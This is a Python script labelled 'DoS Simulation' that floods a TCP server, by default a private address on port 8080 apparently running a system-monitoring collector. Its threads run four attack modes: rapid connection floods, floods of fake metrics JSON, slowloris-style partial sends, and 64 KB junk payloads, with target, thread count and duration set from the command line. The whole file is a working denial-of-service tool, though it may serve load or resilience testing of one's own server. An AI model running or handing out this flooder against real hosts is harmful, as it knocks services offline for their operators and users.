import socket
import threading
import json
import time
import random
import sys
import argparse

SERVER_HOST = "192.168.1.100"
SERVER_PORT = 8080


def flood_thread(thread_id, host, port, mode, stop_event, stats):
    while not stop_event.is_set():
        try:
            if mode == "connection_flood":
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((host, port))
                stats["connections"] += 1
                time.sleep(random.uniform(0.01, 0.05))
                s.close()

            elif mode == "message_flood":
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(2)
                s.connect((host, port))
                stats["connections"] += 1
                for _ in range(200):
                    if stop_event.is_set():
                        break
                    payload = json.dumps({
                        "client_id":    f"dos-{thread_id}",
                        "hostname":     f"flood-{thread_id}",
                        "timestamp":    time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime()),
                        "cpu_percent":  random.uniform(0, 100),
                        "mem_percent":  random.uniform(0, 100),
                        "disk_percent": random.uniform(0, 100),
                        "net_bytes_sent": 0, "net_bytes_recv": 0,
                        "load_avg_1": 0, "load_avg_5": 0, "load_avg_15": 0,
                    }) + "\n"
                    s.sendall(payload.encode())
                    stats["messages"] += 1
                s.close()

            elif mode == "slowloris":
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(30)
                s.connect((host, port))
                stats["connections"] += 1
                while not stop_event.is_set():
                    s.sendall(b'{"client_id": "slow-' + str(thread_id).encode() + b'", "cpu')
                    time.sleep(5)

            elif mode == "large_payload":
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(5)
                s.connect((host, port))
                stats["connections"] += 1
                payload = json.dumps({
                    "client_id":    f"dos-{thread_id}",
                    "hostname":     f"flood-{thread_id}",
                    "timestamp":    time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime()),
                    "cpu_percent":  99.9, "mem_percent": 99.9, "disk_percent": 99.9,
                    "net_bytes_sent": 0,  "net_bytes_recv": 0,
                    "load_avg_1": 99.0, "load_avg_5": 99.0, "load_avg_15": 99.0,
                    "junk": "A" * 65536
                }) + "\n"
                s.sendall(payload.encode())
                stats["messages"] += 1
                time.sleep(0.1)
                s.close()

        except (ConnectionRefusedError, OSError, socket.timeout):
            stats["errors"] += 1
            time.sleep(0.1)
        except Exception:
            stats["errors"] += 1
            time.sleep(0.1)


def run_dos(host, port, mode, num_threads, duration):
    print(f"\n{'='*50}")
    print(f"  DoS Simulation")
    print(f"  Target  : {host}:{port}")
    print(f"  Mode    : {mode}")
    print(f"  Threads : {num_threads}")
    print(f"  Duration: {duration}s")
    print(f"{'='*50}")
    print(f"\n  Starting in 3s... Ctrl+C to stop.\n")
    time.sleep(3)

    stats = {"connections": 0, "messages": 0, "errors": 0}
    stop_event = threading.Event()
    threads = []

    for i in range(num_threads):
        t = threading.Thread(
            target=flood_thread,
            args=(i, host, port, mode, stop_event, stats),
            daemon=True
        )
        t.start()
        threads.append(t)

    start = time.time()
    try:
        while time.time() - start < duration:
            elapsed = time.time() - start
            rate = stats["messages"] / max(elapsed, 1)
            print(
                f"\r  [{elapsed:5.1f}s] "
                f"conns={stats['connections']} "
                f"msgs={stats['messages']} "
                f"errors={stats['errors']} "
                f"rate={rate:.1f}/s   ",
                end="", flush=True
            )
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n\n  [!] Interrupted.")

    stop_event.set()
    elapsed = time.time() - start
    print(f"\n\n{'='*50}")
    print(f"  Done.")
    print(f"  Connections : {stats['connections']}")
    print(f"  Messages    : {stats['messages']}")
    print(f"  Errors      : {stats['errors']}")
    print(f"  Duration    : {elapsed:.1f}s")
    print(f"{'='*50}\n")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="DoS Simulation")
    parser.add_argument("host", nargs="?", default=SERVER_HOST)
    parser.add_argument("port", nargs="?", type=int, default=SERVER_PORT)
    parser.add_argument("--mode", "-m",
        choices=["connection_flood", "message_flood", "slowloris", "large_payload"],
        default="message_flood")
    parser.add_argument("--threads", "-t", type=int, default=50)
    parser.add_argument("--duration", "-d", type=int, default=30)
    args = parser.parse_args()
    run_dos(args.host, args.port, args.mode, args.threads, args.duration)
